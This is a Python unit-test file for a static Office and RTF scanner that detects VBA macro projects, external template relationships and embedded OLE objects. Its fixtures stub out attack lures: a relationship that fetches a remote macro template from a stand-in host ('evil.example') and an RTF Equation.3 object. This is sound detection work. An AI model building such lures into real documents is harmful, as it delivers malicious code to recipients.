"""Unit tests for static Office OOXML macro/external-relationship and RTF scanning."""

from __future__ import annotations

import io
import zipfile

import pytest

from app.analyzers.office_inspector import inspect_office_container


pytestmark = pytest.mark.unit


def test_detects_vba_macro_and_external_template_relationship() -> None:
    """Detect vbaProject.bin and TargetMode=External relationship lures inside OOXML."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("[Content_Types].xml", b"<Types/>")
        zf.writestr("word/document.xml", b"<w:document/>")
        zf.writestr("word/vbaProject.bin", b"dummy-macro-header")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            b'<Relationships><Relationship Id="rId1" Target="https://evil.example/tpl.dotm" TargetMode="External"/></Relationships>',
        )

    res = inspect_office_container(buf.getvalue())
    assert res.is_office_container is True
    assert res.has_vba_macro_project is True
    assert res.has_external_relationship is True
    assert "vba:word/vbaProject.bin" in res.indicators


def test_detects_rtf_embedded_ole_and_ignores_plain_zip() -> None:
    """Flag RTF \\objdata / Equation.3 lures and ignore non-Office plain ZIP files."""
    rtf = b"{\\rtf1\\ansi{\\object\\objautlink\\objclass Equation.3{\\*\\objdata 010500}}}"
    rtf_res = inspect_office_container(rtf)
    assert rtf_res.is_office_container is True
    assert rtf_res.has_rtf_embedded_object is True

    plain_zip = io.BytesIO()
    with zipfile.ZipFile(plain_zip, "w") as zf:
        zf.writestr("notes.txt", b"hello")
    assert inspect_office_container(plain_zip.getvalue()).is_office_container is False
